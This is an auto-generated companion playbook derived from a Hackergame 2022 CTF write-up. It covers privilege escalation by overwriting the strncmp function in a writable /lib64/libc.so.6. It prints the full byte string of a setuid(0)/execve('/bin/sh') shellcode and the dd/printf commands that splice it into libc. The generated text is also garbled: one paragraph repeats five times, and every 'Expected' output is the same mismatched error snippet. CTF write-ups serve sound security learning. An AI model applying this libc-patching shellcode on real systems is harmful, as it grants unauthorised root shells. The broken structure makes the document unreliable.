# 传达不到的文件

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C17028DBA7228107`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/cvhc/传达不到的文件.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/cvhc/传达不到的文件.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Unknown
**Difficulty:** 

## Description

（根据官方题解，/lib64 的 owner 不是 root 应当是属于打包错误） 虽然 chall 读不了，但 /lib64/libc.so.6 居然可以读写。 首先以下测试可以确定 chall 确实动态链接了 libc.so.6： 然后找一个常见的函数注入，我选的是 strncmp，可以看到 chall 确实用到了这个函数： 确定 strncmp 的位置： 网上抄个执行 setuid(0) 和 execve("/bin/sh") 的 shellcode 注入一下： 两个 flag 都一起拿了：

## Concept

（根据官方题解，/lib64 的 owner 不是 root 应当是属于打包错误） 虽然 chall 读不了，但 /lib64/libc.so.6 居然可以读写。 首先以下测试可以确定 chall 确实动态链接了 libc.so.6： 然后找一个常见的函数注入，我选的是 strncmp，可以看到 chall 确实用到了这个函数： 确定 strncmp 的位置： 网上抄个执行 setuid(0) 和 execve("/bin/sh") 的 shellcode 注入一下： 两个 flag 都一起拿了：

## Objective

Reproduce the documented solution for 传达不到的文件 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 传达不到的文件
- 传达不到的文件 (command 2)
- 传达不到的文件 (command 3)

## Tools

strings, file

## Phases

### analysis: 传达不到的文件

（根据官方题解，/lib64 的 owner 不是 root 应当是属于打包错误） 虽然 chall 读不了，但 /lib64/libc.so.6 居然可以读写。 首先以下测试可以确定 chall 确实动态链接了 libc.so.6： 然后找一个常见的函数注入，我选的是 strncmp，可以看到 chall 确实用到了这个函数： 确定 strncmp 的位置： 网上抄个执行 setuid(0) 和 execve("/bin/sh") 的 shellcode 注入一下： 两个 flag 都一起拿了：

Documented artifact:
/ $ sed 's/strncmp/strxxxx/g' libc.so.6 > lib64/libc.so.6
/ $ ./chall
./chall: symbol lookup error: ./chall: undefined symbol: strncmp, version GLIBC_2.2.5

**Expected:** / $ mv lib64/libc.so.6 /
/ $ ./chall 
./chall: error while loading shared libraries: libc.so.6: cannot open shared object file: No such file or directory

### analysis: 传达不到的文件 (command 2)

（根据官方题解，/lib64 的 owner 不是 root 应当是属于打包错误） 虽然 chall 读不了，但 /lib64/libc.so.6 居然可以读写。 首先以下测试可以确定 chall 确实动态链接了 libc.so.6： 然后找一个常见的函数注入，我选的是 strncmp，可以看到 chall 确实用到了这个函数： 确定 strncmp 的位置： 网上抄个执行 setuid(0) 和 execve("/bin/sh") 的 shellcode 注入一下： 两个 flag 都一起拿了：

```bash
readelf -Ws libc.so.6 | grep strncmp
  3000: 00000000000a3120   137 IFUNC   GLOBAL DEFAULT   12 strncmp@@GLIBC_2.2.5
```

**Expected:** / $ mv lib64/libc.so.6 /
/ $ ./chall 
./chall: error while loading shared libraries: libc.so.6: cannot open shared object file: No such file or directory

### analysis: 传达不到的文件 (command 3)

（根据官方题解，/lib64 的 owner 不是 root 应当是属于打包错误） 虽然 chall 读不了，但 /lib64/libc.so.6 居然可以读写。 首先以下测试可以确定 chall 确实动态链接了 libc.so.6： 然后找一个常见的函数注入，我选的是 strncmp，可以看到 chall 确实用到了这个函数： 确定 strncmp 的位置： 网上抄个执行 setuid(0) 和 execve("/bin/sh") 的 shellcode 注入一下： 两个 flag 都一起拿了：

Documented artifact:
/ $ dd if=/lib64/libc.so.6 ibs=16 count=$((0xa3120 / 16)) > libc.so.6
/ $ printf '\x48\x31\xc0\x48\x31\xff\xb0\x69\x0f\x05\x48\x31\xd2\x48\xbb\xff\x2f\x62\x69\x6e\x2f\x73\x68\x48\xc1\xeb\x08\x53\x48\x89\xe7\x48\x31\xc0\x50\x57\x48\x89\xe6\xb0\x3b\x0f\x05\x6a\x01\x5f\x6a\x3c' >> libc.so.6
/ $ dd if=/lib64/libc.so.6 ibs=16 skip=$((0xa3150 / 16)) >> libc.so.6
/ $ cat libc.so.6 > /lib64/libc.so.6

**Expected:** / $ mv lib64/libc.so.6 /
/ $ ./chall 
./chall: error while loading shared libraries: libc.so.6: cannot open shared object file: No such file or directory

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/cvhc/传达不到的文件.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/cvhc/传达不到的文件.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
